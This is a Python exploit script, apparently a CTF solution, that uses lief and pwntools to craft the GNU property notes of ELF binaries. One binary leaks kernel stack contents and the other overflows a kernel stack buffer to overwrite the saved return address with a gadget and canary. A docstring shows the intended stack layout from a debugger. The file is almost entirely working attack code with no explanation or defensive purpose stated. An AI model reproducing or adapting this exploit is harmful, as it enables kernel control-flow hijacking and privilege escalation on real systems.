#!/usr/bin/env python

import lief
from pwn import *

context.bits = 64


def build_leak() -> None:
    bin = lief.ELF.parse("exploit")
    assert bin is not None

    gnote = None
    for note in bin.notes:
        if note.type == lief.ELF.Note.TYPE.GNU_PROPERTY_TYPE_0:
            gnote = note
    assert gnote is not None

    desc = flat(
        # pr_type
        p32(0), # don't activate liechtentstein
        # pr_datasz
        p32(8 * 24),
        # data
        b'A'*(8 * 24),
        # =============
        # pr_type
        p32(0x42),
        # pr_datasz
        p32(8 * 8),
        # data
        0x5555555555555554,
        7331,
        3,
        91,
        0,0,0,0
    )
    gnote.description = list(desc)

    # lief cancer to figure this out
    cfg = lief.ELF.Builder.config_t()
    cfg.notes = True

    bin.write("exploit1", cfg)


def build_write() -> None:
    bin = lief.ELF.parse("exploit")
    assert bin is not None

    gnote = None
    for note in bin.notes:
        if note.type == lief.ELF.Note.TYPE.GNU_PROPERTY_TYPE_0:
            gnote = note
    assert gnote is not None

    """
    We want this state.
    00:0000│-0f0 0xffffc9000088fcf8 ◂— 000000000080000042 [size = 8] [type = 0x42]
    01:0008│ r14 0xffffc9000088fd00 —▸ AAAAAAAAAAAAAAAAAA [padding]
    02:0010│-0e0 0xffffc9000088fd08 ◂— BBBBBBBBBBBBBBBBBB [padding]
    03:0018│-0d8 0xffffc9000088fd10 ◂— 000000000080000043 [size = 8] [type = 0x43]
    04:0020│-0d0 0xffffc9000088fd18 ◂— 0xffffffffc09c604d [rip reflect]
    05:0028│-0c8 0xffffc9000088fd20 ◂— CCCCCCCCCCCCCCCC00 [canary reflect]
    ---------------------------------------------------------------
    06:0030│-0c0 0xffffc9000088fd28 ◂— CCCCCCCCCCCCCCCC00
    07:0038│-0b8 0xffffc9000088fd30 ◂— 0xffffffffc09c604d
    08:0040│ rsp 0xffffc9000088fd38 ◂— 000000000080000043
    09:0048│-0a8 0xffffc9000088fd40 ◂— BBBBBBBBBBBBBBBBBB
    0a:0050│-0a0 0xffffc9000088fd48 —▸ AAAAAAAAAAAAAAAAAA
    0b:0058│-098 0xffffc9000088fd50 ◂— 0
    0c:0060│-090 0xffffc9000088fd58 —▸ 0xffff8880084d6d88
    0d:0068│-088 0xffffc9000088fd60 —▸ 0xffffffffc09c604d saved rip
    """
    padding_to_eob = 0x400 - 4 * 2 - 8 * 8 - 8
    # idk man
    padding_to_eob -= 0x10
    desc = flat(
        # padding
        flat(
            # pr_type
            p32(0),
            # pr_datasz
            p32(padding_to_eob),
            # data
            b"A" * padding_to_eob,
        ),
        # reflect the rip and canary into place
        flat(
            # pr_type
            p32(0x42),
            # pr_datasz
            p32(8 * 8),
            # data
            0xffffffffc05a0060,  # gadget. default not correct
            0xfeedfacefeedface,
            0xfeedfacefeedface,
            0xfeedfacefeedface,
            0xfeedfacefeedface,
            0xfeedfacefeedface,
            0xfeedfacefeedface,
            0xDEADBEEFCAFEBABE, # canary
        ),
    )
    gnote.description = list(desc)

    # lief cancer to figure this out
    cfg = lief.ELF.Builder.config_t()
    cfg.notes = True

    bin.write("exploit2", cfg)


if __name__ == "__main__":
    build_leak()
    build_write()
